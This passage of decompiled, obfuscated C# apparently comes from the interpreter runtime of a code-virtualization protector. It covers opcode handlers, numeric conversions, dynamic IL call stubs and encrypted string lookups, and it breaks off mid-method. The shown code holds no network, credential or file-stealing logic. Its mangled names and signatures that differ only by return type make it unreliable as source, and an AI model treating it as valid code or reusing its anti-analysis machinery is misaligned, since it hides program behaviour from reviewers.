		public static _000E_2001 _000E_2005_2000;

		public static _000E_2001 _0006_2005_2000;

		public static _000E_2001 _0003_2005_2000;

		public static _000E_2001 _0002_2005_2000;

		public static _000E_2001 _0005_2005_2000;

		public static _000E_2001 _000F_2005_2000;

		public static _000E_2001 _0008_2009_2000;

		public static _000E_2001 _000E_2009_2000;

		public static _000E_2001 _0006_2009_2000;

		public static _000E_2001 _0003_2009_2000;

		public static _000E_2001 _0002_2009_2000;

		public static _000E_2001 _0005_2009_2000;

		public static _000E_2001 _000F_2009_2000;

		public static _000E_2001 _0008_2001_2007;

		public static _000E_2001 _000E_2001_2007;

		public static _000E_2001 _0006_2001_2007;

		public static _000E_2001 _0003_2001_2007;

		public static _000E_2001 _0002_2001_2007;

		public static _000E_2001 _0005_2001_2007;

		public static _000E_2001 _000F_2001_2007;

		public static _000E_2001 _0008_2004_2007;

		public static _000E_2001 _000E_2004_2007;

		public static _000E_2001 _0006_2004_2007;

		public static _000E_2001 _0003_2004_2007;

		public static _000E_2001 _0002_2004_2007;

		public static _000E_2001 _0005_2004_2007;

		public static _000E_2001 _000F_2004_2007;

		public static _000E_2001 _0008_2006_2007;

		public static _000E_2001 _000E_2006_2007;

		public static _000E_2001 _0006_2006_2007;

		public static _000E_2001 _0003_2006_2007;

		public static _000E_2001 _0002_2006_2007;

		public static _000E_2001 _0005_2006_2007;

		public static _000E_2001 _000F_2006_2007;

		public static _000E_2001 _0008_200A_2007;

		public static _000E_2001 _000E_200A_2007;

		public static _000E_2001 _0006_200A_2007;

		public static _000E_2001 _0003_200A_2007;

		public static _000E_2001 _0002_200A_2007;

		public static _000E_2001 _0005_200A_2007;

		public static _000E_2001 _000F_200A_2007;

		public static _000E_2001 _0008_2008_2007;

		public static _000E_2001 _000E_2008_2007;
	}

	private sealed class _0002_2001<_0008> : IComparer<KeyValuePair<int, _0008>>
	{
		private readonly Comparison<_0008> _0008;

		public _0002_2001(Comparison<_0008> _0008)
		{
			this._0008 = _0008;
		}

		public int Compare(KeyValuePair<int, _0008> _0008, KeyValuePair<int, _0008> _000E)
		{
			int num = this._0008(_0008.Value, _000E.Value);
			if (num == 0)
			{
				return _000E.Key.CompareTo(_0008.Key);
			}
			return num;
		}
	}

	private sealed class _0003
	{
		private string m__0008;

		private Type _000E;

		public string _0008()
		{
			return this.m__0008;
		}

		public void _0008(string _0008)
		{
			this.m__0008 = _0008;
		}

		public Type _0008()
		{
			return _000E;
		}

		public void _0008(Type _0008)
		{
			_000E = _0008;
		}
	}

	private sealed class _0003_2001 : IDisposable
	{
		public _0002_2006 _0008;

		public _0003_2001_2000 _000E;

		public global::_0008_2001 _0006;

		public long _0003;

		public void Dispose()
		{
			IDisposable disposable = _000E;
			if (disposable != null)
			{
				disposable.Dispose();
				disposable = null;
			}
			if (_0006 != null)
			{
				_0006.Dispose();
				_0006 = null;
			}
		}
	}

	private static class _0005
	{
		public static readonly bool _0008;

		static _0005()
		{
			try
			{
				global::_0005_200A._0005._0008 = _0008();
			}
			catch
			{
				global::_0005_200A._0005._0008 = false;
			}
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		private static bool _0008()
		{
			if (typeof(DynamicMethod).IsAbstract)
			{
				return false;
			}
			try
			{
				new DynamicMethod(string.Empty, typeof(void), Type.EmptyTypes);
			}
			catch (PlatformNotSupportedException)
			{
				return false;
			}
			return true;
		}
	}

	private struct _0005_2001
	{
		public readonly byte _0008;

		public readonly _000E_2001 _000E;

		public _0005_2001(_000F_2005 _0008, _000E_2001 _000E)
		{
			this._0008 = _0008._0008();
			this._000E = _000E;
		}
	}

	private delegate object _0006(object _0008, object[] _000E);

	[Serializable]
	private sealed class _0006_2001
	{
		public static readonly _0006_2001 _0008 = new _0006_2001();

		public static Comparison<_000E_2005> _000E;

		internal int _0008(_000E_2005 _0008, _000E_2005 _000E)
		{
			if (_0008._000E() == _000E._000E())
			{
				return _000E._0006().CompareTo(_0008._0006());
			}
			return _0008._000E().CompareTo(_000E._000E());
		}
	}

	private struct _0008 : IEquatable<_0008>
	{
		private readonly MethodBase m__0008;

		private readonly bool _000E;

		public _0008(MethodBase _0008, bool _000E)
		{
			this.m__0008 = _0008;
			this._000E = _000E;
		}

		[_0002_2005]
		public MethodBase _0008()
		{
			return this.m__0008;
		}

		[_0002_2005]
		public bool _0008()
		{
			return _000E;
		}

		public override int GetHashCode()
		{
			return this._0008().GetHashCode() ^ this._0008().GetHashCode();
		}

		public override bool Equals(object _0008)
		{
			if (_0008 is _0008 obj)
			{
				return Equals(obj);
			}
			return false;
		}

		public bool Equals(_0008 _0008)
		{
			if (this._0008() == _0008._0008())
			{
				return this._0008() == _0008._0008();
			}
			return false;
		}
	}

	private static class _0008_2001
	{
		private static readonly Dictionary<MethodBase, MethodInfo> m__0008 = new Dictionary<MethodBase, MethodInfo>();

		[MethodImpl(MethodImplOptions.NoInlining)]
		public static MethodBase _0008(_0005_200A _0008, _000E_2004_2000 _000E, MethodBase _0006, bool _0003)
		{
			lock (global::_0005_200A._0008_2001.m__0008)
			{
				if (global::_0005_200A._0008_2001.m__0008.TryGetValue(_0006, out var value))
				{
					return value;
				}
				Type returnType = ((!(_0006 is MethodInfo methodInfo)) ? global::_0005_200A.m__0002_2001 : methodInfo.ReturnType);
				ParameterInfo[] parameters = _0006.GetParameters();
				Type[] array;
				if (_0006.IsStatic)
				{
					array = new Type[parameters.Length];
					for (int i = 0; i < parameters.Length; i++)
					{
						array[i] = parameters[i].ParameterType;
					}
				}
				else
				{
					array = new Type[parameters.Length + 1];
					Type type = _0006.DeclaringType;
					if (type.IsValueType)
					{
						type = type.MakeByRefType();
						_0003 = false;
					}
					array[0] = type;
					for (int j = 0; j < parameters.Length; j++)
					{
						array[j + 1] = parameters[j].ParameterType;
					}
				}
				string empty = string.Empty;
				if (value == null)
				{
					value = new DynamicMethod(empty, returnType, array, _0008._0008(_000E._0008(), _000E: true), skipVisibility: true);
				}
				ILGenerator iLGenerator = ((DynamicMethod)value).GetILGenerator();
				for (int k = 0; k < array.Length; k++)
				{
					iLGenerator.Emit(OpCodes.Ldarg, k);
				}
				if (_0006 is ConstructorInfo con)
				{
					iLGenerator.Emit(_0003 ? OpCodes.Callvirt : OpCodes.Call, con);
				}
				else
				{
					iLGenerator.Emit(_0003 ? OpCodes.Callvirt : OpCodes.Call, (MethodInfo)_0006);
				}
				iLGenerator.Emit(OpCodes.Ret);
				global::_0005_200A._0008_2001.m__0008.Add(_0006, value);
				return value;
			}
		}
	}

	private static class _0008_2004
	{
		private delegate void _0002();

		private delegate void _0002_2001<in _0008>(_0008 _0008);

		private delegate void _0002_2004<in _0008, in _000E>(_0008 _0008, _000E _000E);

		private delegate void _0003<in _0008, in _000E, in _0006, in _0003, in _0002, in _0005>(_0008 _0008, _000E _000E, _0006 _0006, _0003 _0003, _0002 _0002, _0005 _0005);

		private delegate void _0003_2001<in _0008, in _000E, in _0006, in _0003, in _0002, in _0005, in _000F>(_0008 _0008, _000E _000E, _0006 _0006, _0003 _0003, _0002 _0002, _0005 _0005, _000F _000F);

		private delegate _0008_2001 _0003_2004<in _0008, in _000E, in _0006, in _0003, in _0002, in _0005, in _000F, out _0008_2001>(_0008 _0008, _000E _000E, _0006 _0006, _0003 _0003, _0002 _0002, _0005 _0005, _000F _000F);

		private delegate void _0005<in _0008, in _000E, in _0006>(_0008 _0008, _000E _000E, _0006 _0006);

		private delegate _000E_2001 _0005_2001<in _0008, in _000E, in _0006, in _0003, in _0002, in _0005, in _000F, in _0008_2001, out _000E_2001>(_0008 _0008, _000E _000E, _0006 _0006, _0003 _0003, _0002 _0002, _0005 _0005, _000F _000F, _0008_2001 _0008_2001);

		private delegate void _0005_2004<in _0008, in _000E, in _0006, in _0003, in _0002, in _0005, in _000F, in _0008_2001, in _000E_2001>(_0008 _0008, _000E _000E, _0006 _0006, _0003 _0003, _0002 _0002, _0005 _0005, _000F _000F, _0008_2001 _0008_2001, _000E_2001 _000E_2001);

		private delegate void _0006<in _0008, in _000E, in _0006, in _0003, in _0002>(_0008 _0008, _000E _000E, _0006 _0006, _0003 _0003, _0002 _0002);

		private delegate _0008 _0006_2001<out _0008>();

		private delegate void _0006_2004<in _0008, in _000E, in _0006, in _0003, in _0002, in _0005, in _000F, in _0008_2001>(_0008 _0008, _000E _000E, _0006 _0006, _0003 _0003, _0002 _0002, _0005 _0005, _000F _000F, _0008_2001 _0008_2001);

		private delegate _0006_2001 _0008<in _0008, in _000E, in _0006, in _0003, in _0002, in _0005, in _000F, in _0008_2001, in _000E_2001, out _0006_2001>(_0008 _0008, _000E _000E, _0006 _0006, _0003 _0003, _0002 _0002, _0005 _0005, _000F _000F, _0008_2001 _0008_2001, _000E_2001 _000E_2001);

		private delegate _000F _0008_2001<in _0008, in _000E, in _0006, in _0003, in _0002, in _0005, out _000F>(_0008 _0008, _000E _000E, _0006 _0006, _0003 _0003, _0002 _0002, _0005 _0005);

		private delegate _0003 _0008_2004<in _0008, in _000E, in _0006, out _0003>(_0008 _0008, _000E _000E, _0006 _0006);

		private delegate void _000E<in _0008, in _000E, in _0006, in _0003>(_0008 _0008, _000E _000E, _0006 _0006, _0003 _0003);

		private delegate _000E _000E_2001<in _0008, out _000E>(_0008 _0008);

		private delegate _0005 _000E_2004<in _0008, in _000E, in _0006, in _0003, in _0002, out _0005>(_0008 _0008, _000E _000E, _0006 _0006, _0003 _0003, _0002 _0002);

		private delegate _0002 _000F<in _0008, in _000E, in _0006, in _0003, out _0002>(_0008 _0008, _000E _000E, _0006 _0006, _0003 _0003);

		private delegate _0006 _000F_2001<in _0008, in _000E, out _0006>(_0008 _0008, _000E _000E);

		private static readonly Dictionary<MethodBase, KeyValuePair<Type, MethodInfo>> m__0008 = new Dictionary<MethodBase, KeyValuePair<Type, MethodInfo>>();

		[MethodImpl(MethodImplOptions.NoInlining)]
		public static object _0008(object _0008, MethodBase _000E, out MethodInfo _0006)
		{
			KeyValuePair<Type, MethodInfo> keyValuePair = global::_0005_200A._0008_2004._0008(_000E);
			Delegate result = (Delegate)Activator.CreateInstance(keyValuePair.Key, _0008, _000E.MethodHandle.GetFunctionPointer());
			_0006 = keyValuePair.Value;
			return result;
		}

		private static KeyValuePair<Type, MethodInfo> _0008(MethodBase _0008)
		{
			lock (global::_0005_200A._0008_2004.m__0008)
			{
				if (global::_0005_200A._0008_2004.m__0008.TryGetValue(_0008, out var value))
				{
					return value;
				}
				Type type = (_0008 as MethodInfo)?.ReturnType ?? global::_0005_200A.m__0002_2001;
				bool flag = type != global::_0005_200A.m__0002_2001;
				ParameterInfo[] parameters = _0008.GetParameters();
				if (parameters.Length > 9)
				{
					throw new Exception(string.Format(_0006_001A._0008(588430553), parameters.Length));
				}
				Type[] array = new Type[parameters.Length + (flag ? 1 : 0)];
				for (int i = 0; i < parameters.Length; i++)
				{
					Type parameterType = parameters[i].ParameterType;
					if (parameterType.IsByRef || parameterType.IsPointer)
					{
						throw new Exception(_0006_001A._0008(588430519));
					}
					array[i] = parameterType;
				}
				if (flag)
				{
					array[array.Length - 1] = type;
				}
				Type type2 = (flag ? global::_0005_200A._0008_2004._0008(array) : _000E(array));
				MethodInfo method = type2.GetMethod(_0006_001A._0008(588428152));
				value = new KeyValuePair<Type, MethodInfo>(type2, method);
				global::_0005_200A._0008_2004.m__0008.Add(_0008, value);
				return value;
			}
		}

		private static Type _0008(Type[] _0008)
		{
			return _0008.Length switch
			{
				1 => typeof(_0006_2001<>).MakeGenericType(_0008), 
				2 => typeof(_000E_2001<, >).MakeGenericType(_0008), 
				3 => typeof(_000F_2001<, , >).MakeGenericType(_0008), 
				4 => typeof(_0008_2004<, , , >).MakeGenericType(_0008), 
				5 => typeof(_000F<, , , , >).MakeGenericType(_0008), 
				6 => typeof(_000E_2004<, , , , , >).MakeGenericType(_0008), 
				7 => typeof(_0008_2001<, , , , , , >).MakeGenericType(_0008), 
				8 => typeof(_0003_2004<, , , , , , , >).MakeGenericType(_0008), 
				9 => typeof(_0005_2001<, , , , , , , , >).MakeGenericType(_0008), 
				10 => typeof(_0008<, , , , , , , , , >).MakeGenericType(_0008), 
				_ => null, 
			};
		}

		private static Type _000E(Type[] _0008)
		{
			return _0008.Length switch
			{
				0 => typeof(_0002), 
				1 => typeof(_0002_2001<>).MakeGenericType(_0008), 
				2 => typeof(_0002_2004<, >).MakeGenericType(_0008), 
				3 => typeof(_0005<, , >).MakeGenericType(_0008), 
				4 => typeof(_000E<, , , >).MakeGenericType(_0008), 
				5 => typeof(_0006<, , , , >).MakeGenericType(_0008), 
				6 => typeof(_0003<, , , , , >).MakeGenericType(_0008), 
				7 => typeof(_0003_2001<, , , , , , >).MakeGenericType(_0008), 
				8 => typeof(_0006_2004<, , , , , , , >).MakeGenericType(_0008), 
				9 => typeof(_0005_2004<, , , , , , , , >).MakeGenericType(_0008), 
				_ => null, 
			};
		}
	}

	private struct _000E
	{
		private readonly uint m__0008;

		private readonly object m__000E;

		public _000E(uint _0008)
		{
			this.m__0008 = _0008;
			m__000E = null;
		}

		public _000E(uint _0008, object _000E)
		{
			this.m__0008 = _0008;
			this.m__000E = _000E;
		}

		[_0002_2005]
		public uint _0008()
		{
			return this.m__0008;
		}

		[_0002_2005]
		public object _0008()
		{
			return m__000E;
		}
	}

	private delegate void _000E_2001(_0005_200A _0008, global::_0005 _000E);

	private sealed class _000F
	{
	}

	private struct _000F_2001
	{
		public bool _0008;
	}

	private byte[] m__0005_2001;

	private static Type m__0002_2001 = typeof(void);

	private static Type m__0003_200A = typeof(MethodBase);

	private uint m__0003_2001;

	private static object m__000E_2006 = new object();

	private static readonly Dictionary<MethodBase, int> m__0006_2008 = new Dictionary<MethodBase, int>(256);

	private object m__0003_2004;

	private readonly Stack<_000E> m__0008 = new Stack<_000E>();

	private long m__0008_2006;

	private static Type m__0005_2004 = typeof(Assembly);

	private global::_0005[] m__0002_200A;

	private Stream m__000E;

	private global::_0005 m__0003_2006;

	private Type m__0006;

	private static Type m__0002_2006 = typeof(RuntimeHelpers);

	private uint? m__0008_2008;

	private _0003_2001_2000 m__0002_2008;

	private static Type m__0005_2006 = typeof(_000F);

	private readonly Module m__0003_2008;

	private uint m__0003;

	private object[] m__000F;

	private Type[] m__0006_2001;

	private global::_0005[] m__0005_200A;

	private static Dictionary<int, _0005_2001> m__000F_2001;

	private global::_0005 m__000F_2004;

	private static readonly Dictionary<int, object> m__000E_200A = new Dictionary<int, object>();

	private Type[] m__000E_2008;

	private static Type m__0002_2004 = typeof(object[]);

	private bool m__000E_2004;

	private readonly _0002_200B m__000F_2006;

	private static readonly Dictionary<_0008, _0006> m__0006_2004 = new Dictionary<_0008, _0006>(256);

	private readonly Stack<global::_0005> m__0008_2004 = new Stack<global::_0005>(16);

	private uint m__0008_2001;

	private static Type m__0002 = typeof(IntPtr);

	private bool m__0006_2006;

	private _000E_2004_2000 m__0008_200A;

	private _000E_2005[] m__0006_200A;

	private Stack<_0003_2001> m__000F_200A;

	private static readonly Dictionary<MethodBase, object> m__0005 = new Dictionary<MethodBase, object>();

	private _0003_2001_2000 m__000E_2001;

	public _0005_200A(_0002_200B _0008, Module _000E)
	{
		this.m__000F_2006 = _0008;
		this.m__0003_2008 = _000E;
		this._000E();
	}

	public _0005_200A(_0002_200B _0008)
		: this(_0008, typeof(_0005_200A).Module)
	{
	}

	private static void _0006_2000_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002(_0008: false);
	}

	private static void _0008_2003(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(_0008: false);
	}

	private void _000E(global::_0005 _0008)
	{
		if (((global::_000F)_000E())._0008() != 0)
		{
			this.m__0008.Push(new _000E(this.m__0003, this.m__0003_2004));
			this.m__0006_2006 = false;
		}
		_0003();
	}

	private static global::_0005 _0002(global::_0005 _0008, global::_0005 _000E, bool _0006, bool _0003)
	{
		if (_0008._0008() == 1)
		{
			if (_000E._0008() == 1)
			{
				if (!_0003)
				{
					int num = ((global::_000F)_0008)._0008();
					int num2 = ((global::_000F)_000E)._0008();
					int num3 = ((!_0006) ? (num * num2) : checked(num * num2));
					return new global::_000F(num3);
				}
				uint num4 = (uint)((global::_000F)_0008)._0008();
				uint num5 = (uint)((global::_000F)_000E)._0008();
				uint num6 = ((!_0006) ? (num4 * num5) : checked(num4 * num5));
				return new global::_000F((int)num6);
			}
			if (_000E._0008() == 13)
			{
				return global::_0005_200A._000E(new _000E_2009(((global::_000F)_0008)._0008()), _000E, _0006, _0003);
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType == typeof(long) || underlyingType == typeof(ulong))
				{
					return global::_0005_200A._000E(new _000E_2009(((global::_000F)_0008)._0008()), new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008())), _0006, _0003);
				}
				return _0002(_0008, new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())), _0006, _0003);
			}
		}
		if (_0008._0008() == 13)
		{
			if (_000E._0008() == 13)
			{
				return global::_0005_200A._000E(_0008, _000E, _0006, _0003);
			}
			if (_000E._0008() == 1)
			{
				return global::_0005_200A._000E(_0008, new _000E_2009(((global::_000F)_000E)._0008()), _0006, _0003);
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType2 = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType2 == typeof(long) || underlyingType2 == typeof(ulong))
				{
					return global::_0005_200A._000E(_0008, new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008())), _0006, _0003);
				}
				return global::_0005_200A._000E(_0008, new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())), _0006, _0003);
			}
		}
		if (_0008._0008() == 8 && _000E._0008() == 8)
		{
			_0005_2009 obj = new _0005_2009();
			obj._0008(((_0005_2009)_0008)._0008() * ((_0005_2009)_000E)._0008());
			return obj;
		}
		if (_0008._0008() == 19)
		{
			Type underlyingType3 = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
			if (underlyingType3 == typeof(long) || underlyingType3 == typeof(ulong))
			{
				return _0002(new _000E_2009(Convert.ToInt64(_0008._0005_2008_2006_2000_0008())), _000E, _0006, _0003);
			}
			return _0002(new global::_000F(Convert.ToInt32(_0008._0005_2008_2006_2000_0008())), _000E, _0006, _0003);
		}
		throw new InvalidOperationException();
	}

	private static void _0005_2006_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		_0008._0003(new global::_000F(checked(obj._0008() switch
		{
			1 => (int)(uint)((global::_000F)obj)._0008(), 
			13 => (int)(ulong)((_000E_2009)obj)._0008(), 
			19 => (int)Convert.ToUInt64(((_0008_0003)obj)._0008()), 
			8 => (int)((_0005_2009)obj)._0008(), 
			0 => (IntPtr.Size != 4) ? ((int)(ulong)(long)((_0005_2003)obj)._0008()) : ((int)(uint)(int)((_0005_2003)obj)._0008()), 
			_ => throw new InvalidOperationException(), 
		})));
	}

	private void _000E_2001()
	{
	}

	private static void _0003_200B(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		_0008._0003(new global::_000F(global::_0005_200A._000E(obj2, obj) ? 1 : 0));
	}

	[_000E_2000(2)]
	private bool _0008([_0003_2004_2000(1)] MethodBase _0008, object _000E, ref object _0006, [_0003_2004_2000(new byte[] { 1, 2 })] object[] _0003)
	{
		Type declaringType = _0008.DeclaringType;
		if (declaringType == null)
		{
			return false;
		}
		if (global::_0003_2002._0008(declaringType))
		{
			string name = _0008.Name;
			if (name.Equals(_0006_001A._0008(588428199), StringComparison.Ordinal))
			{
				_0006 = _000E != null;
			}
			else if (name.Equals(_0006_001A._0008(588428212), StringComparison.Ordinal))
			{
				if (_000E == null)
				{
					return ((bool?)null).Value;
				}
				_0006 = _000E;
			}
			else if (name.Equals(_0006_001A._0008(588427844), StringComparison.Ordinal))
			{
				switch (_0003.Length)
				{
				case 0:
					_0006 = _000E;
					break;
				case 1:
					if (_000E != null)
					{
						_0006 = _000E;
					}
					else
					{
						_0006 = _0003[0];
					}
					break;
				default:
					return false;
				}
			}
			else
			{
				if (_000E != null || _0008.IsStatic)
				{
					return false;
				}
				_0006 = null;
			}
			return true;
		}
		if (declaringType == global::_0005_200A.m__0005_2004)
		{
			string name2 = _0008.Name;
			if (name2.Equals(_0006_001A._0008(588427868), StringComparison.Ordinal))
			{
				_0006 = global::_0003_2002._0005;
				return true;
			}
			if (this.m__000F != null && name2.Equals(_0006_001A._0008(588427889), StringComparison.Ordinal))
			{
				object[] array = this.m__000F;
				for (int i = 0; i < array.Length; i++)
				{
					if (array[i] is Assembly assembly)
					{
						_0006 = assembly;
						return true;
					}
				}
			}
		}
		else if (declaringType == global::_0005_200A.m__0003_200A)
		{
			if (_0008.Name.Equals(_0006_001A._0008(588427784), StringComparison.Ordinal))
			{
				if (this.m__000F != null)
				{
					object[] array = this.m__000F;
					for (int i = 0; i < array.Length; i++)
					{
						if (array[i] is MethodBase methodBase)
						{
							_0006 = methodBase;
							return true;
						}
					}
				}
				_0006 = MethodBase.GetCurrentMethod();
				return true;
			}
		}
		else if (declaringType.IsArray && declaringType.GetArrayRank() >= 2)
		{
			return this._000E(_0008, _000E, ref _0006, _0003);
		}
		return false;
	}

	public object _0008(Stream _0008, string _000E, object[] _0006)
	{
		return this._0008(_0008, _000E, _0006, null, null, null);
	}

	private void _0008(ref _000F_2001 _0008)
	{
		if (_0008._0008)
		{
			Monitor.Exit(global::_0005_200A.m__000E_2006);
		}
	}

	private static void _000E_2004(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(typeof(double));
	}

	private void _0003(global::_0005 _0008)
	{
		if (_0008 == null)
		{
			throw new ArgumentNullException(_0006_001A._0008(588428738));
		}
		global::_0005 obj;
		if (_0008._0008() != null)
		{
			obj = _0008;
		}
		else
		{
			switch (_0008._0008())
			{
			case 22:
			{
				_0005_2009 obj10 = new _0005_2009();
				obj10._0008(((_000F_2007)_0008)._0008());
				obj10._0008(_0008._0008());
				obj = obj10;
				break;
			}
			case 12:
			{
				global::_000F obj9 = new global::_000F(((_0002_2001_2000)_0008)._0008());
				obj9._0008(_0008._0008());
				obj = obj9;
				break;
			}
			case 26:
			{
				global::_000F obj8 = new global::_000F(((_0006_2008)_0008)._0008());
				obj8._0008(_0008._0008());
				obj = obj8;
				break;
			}
			case 17:
			{
				global::_000F obj11 = new global::_000F(((_000E_2003)_0008)._0008());
				obj11._0008(_0008._0008());
				obj = obj11;
				break;
			}
			case 16:
			{
				global::_000F obj6 = new global::_000F(((_0008_2006)_0008)._0008());
				obj6._0008(_0008._0008());
				obj = obj6;
				break;
			}
			case 3:
			{
				global::_000F obj5 = new global::_000F((int)((_000F_2008)_0008)._0008());
				obj5._0008(_0008._0008());
				obj = obj5;
				break;
			}
			case 14:
			{
				_000E_2009 obj7 = new _000E_2009((long)((_0006_200B)_0008)._0008());
				obj7._0008(_0008._0008());
				obj = obj7;
				break;
			}
			case 15:
			{
				global::_000F obj4 = new global::_000F(((_0008_2001_2000)_0008)._0008() ? 1 : 0);
				obj4._0008(_0008._0008());
				obj = obj4;
				break;
			}
			case 6:
			{
				global::_000F obj3 = new global::_000F(((_0006_2001_2000)_0008)._0008());
				obj3._0008(_0008._0008());
				obj = obj3;
				break;
			}
			case 7:
			{
				object obj2 = _0008._0005_2008_2006_2000_0008();
				if (obj2 == null)
				{
					obj = _0008;
					break;
				}
				Type type = obj2.GetType();
				if (type.HasElementType && !type.IsArray)
				{
					type = type.GetElementType();
				}
				obj = ((!(type != null) || type.IsValueType || type.IsEnum) ? global::_0005._0008(obj2, type) : _0008);
				break;
			}
			default:
				obj = _0008;
				break;
			}
		}
		if (this.m__000F_2004 != null)
		{
			if (this.m__0003_2006 != null)
			{
				this.m__0008_2004.Push(this.m__0003_2006);
			}
			this.m__0003_2006 = this.m__000F_2004;
		}
		this.m__000F_2004 = obj;
	}

	private static void _0006_2004_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(typeof(uint));
	}

	private void _0008_2001(bool _0008)
	{
		global::_0005 obj = _000E();
		_0003(new global::_000F(obj._0008() switch
		{
			1 => (int)((!_0008) ? ((ushort)((global::_000F)obj)._0008()) : checked((uint)((global::_000F)obj)._0008())), 
			13 => (int)((!_0008) ? ((_000E_2009)obj)._0008() : checked((uint)((_000E_2009)obj)._0008())), 
			19 => (int)((!_0008) ? Convert.ToUInt64(((_0008_0003)obj)._0008()) : checked((uint)Convert.ToUInt64(((_0008_0003)obj)._0008()))), 
			8 => (int)((!_0008) ? ((uint)((_0005_2009)obj)._0008()) : checked((uint)((_0005_2009)obj)._0008())), 
			0 => (int)((IntPtr.Size != 4) ? ((!_0008) ? ((long)((_0005_2003)obj)._0008()) : checked((uint)(ulong)(long)((_0005_2003)obj)._0008())) : ((!_0008) ? ((int)((_0005_2003)obj)._0008()) : ((int)checked((uint)(int)((_0005_2003)obj)._0008())))), 
			20 => (int)((UIntPtr.Size != 4) ? ((!_0008) ? ((ulong)((_0003_2006)obj)._0008()) : checked((uint)(ulong)((_0003_2006)obj)._0008())) : ((!_0008) ? ((uint)((_0003_2006)obj)._0008()) : ((uint)((_0003_2006)obj)._0008()))), 
			_ => throw new InvalidOperationException(), 
		}));
	}

	private static void _000E_2005(_0005_200A _0008, global::_0005 _000E)
	{
		throw new NotSupportedException(_0006_001A._0008(588427370));
	}

	private static void _000E_2008(_0005_200A _0008, global::_0005 _000E)
	{
		global::_000F obj = (global::_000F)_000E;
		MethodBase methodBase = _0008._0008(obj._0008());
		_000F_2001_2000 obj2 = new _000F_2001_2000();
		obj2._0008(methodBase);
		_0008._0003(obj2);
	}

	private void _0008(_0003_2001_2000 _0008)
	{
	}

	private static void _0002_200A(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002();
	}

	private static void _0003_2009_2000(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		Type type = _0008._0008(num, _000E: true);
		_0008._0006(type);
	}

	private static object _000E(MethodBase _0008, object _000E, object[] _0006, bool _0003)
	{
		if (!global::_0005_200A._0005._0008)
		{
			return global::_0005_200A._0008(_0008, _000E, _0006);
		}
		return global::_0005_200A._0008(_0008, _000E, _0006, _0003);
	}

	private static void _0002_2006_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(_000E);
	}

	private void _0008(ref _000F_2001 _0008, MethodBase _000E, bool _0006)
	{
		bool flag = false;
		if (_000E.DeclaringType == typeof(Interlocked) && _000E.IsStatic)
		{
			string name = _000E.Name;
			if (name == _0006_001A._0008(588429027) || name == _0006_001A._0008(588429033) || name == _0006_001A._0008(588428931) || name == _0006_001A._0008(588428947) || name == _0006_001A._0008(588428964) || name == _0006_001A._0008(588428980))
			{
				flag = true;
			}
		}
		if (flag)
		{
			try
			{
			}
			finally
			{
				Monitor.Enter(global::_0005_200A.m__000E_2006);
				_0008._0008 = true;
			}
		}
	}

	private void _0002_2001(bool _0008)
	{
		global::_0005 obj = _000E();
		_0003(new _000E_2009(obj._0008() switch
		{
			1 => (!_0008) ? ((uint)((global::_000F)obj)._0008()) : checked((uint)((global::_000F)obj)._0008()), 
			13 => (!_0008) ? ((_000E_2009)obj)._0008() : ((long)checked((ulong)((_000E_2009)obj)._0008())), 
			19 => (long)((!_0008) ? Convert.ToUInt64(((_0008_0003)obj)._0008()) : Convert.ToUInt64(((_0008_0003)obj)._0008())), 
			8 => (long)((!_0008) ? ((ulong)((_0005_2009)obj)._0008()) : checked((ulong)((_0005_2009)obj)._0008())), 
			0 => (IntPtr.Size != 4) ? ((!_0008) ? ((long)((_0005_2003)obj)._0008()) : ((long)checked((ulong)(long)((_0005_2003)obj)._0008()))) : ((!_0008) ? ((uint)(int)((_0005_2003)obj)._0008()) : checked((uint)(int)((_0005_2003)obj)._0008())), 
			20 => (long)((UIntPtr.Size != 4) ? ((!_0008) ? ((ulong)((_0003_2006)obj)._0008()) : ((ulong)((_0003_2006)obj)._0008())) : ((!_0008) ? ((uint)((_0003_2006)obj)._0008()) : ((uint)((_0003_2006)obj)._0008()))), 
			_ => throw new InvalidOperationException(), 
		}));
	}

	private void _000E(Type _0008)
	{
		object obj = _000E()._0005_2008_2006_2000_0008();
		long num = this._0008();
		Array array = (Array)_000E()._0005_2008_2006_2000_0008();
		this._0008(_0008, obj, num, array);
	}

	private static void _0002_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(_000E);
	}

	private static void _0002_2007_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(_0008: true, _000E: false);
	}

	private static void _000E_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		_0008._0003(new global::_000F(global::_0005_200A._0008(obj2, obj) ? 1 : 0));
	}

	private static void _0008_2006_2007(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		_0008._0003(new global::_000F(checked(obj._0008() switch
		{
			1 => (ushort)(uint)((global::_000F)obj)._0008(), 
			13 => (ushort)(ulong)((_000E_2009)obj)._0008(), 
			19 => (ushort)Convert.ToUInt64(((_0008_0003)obj)._0008()), 
			8 => (ushort)((_0005_2009)obj)._0008(), 
			0 => (IntPtr.Size != 4) ? ((ushort)(ulong)(long)((_0005_2003)obj)._0008()) : ((ushort)(uint)(int)((_0005_2003)obj)._0008()), 
			_ => throw new InvalidOperationException(), 
		})));
	}

	private long _0008()
	{
		global::_0005 obj = _000E();
		return obj._0008() switch
		{
			1 => ((global::_000F)obj)._0008(), 
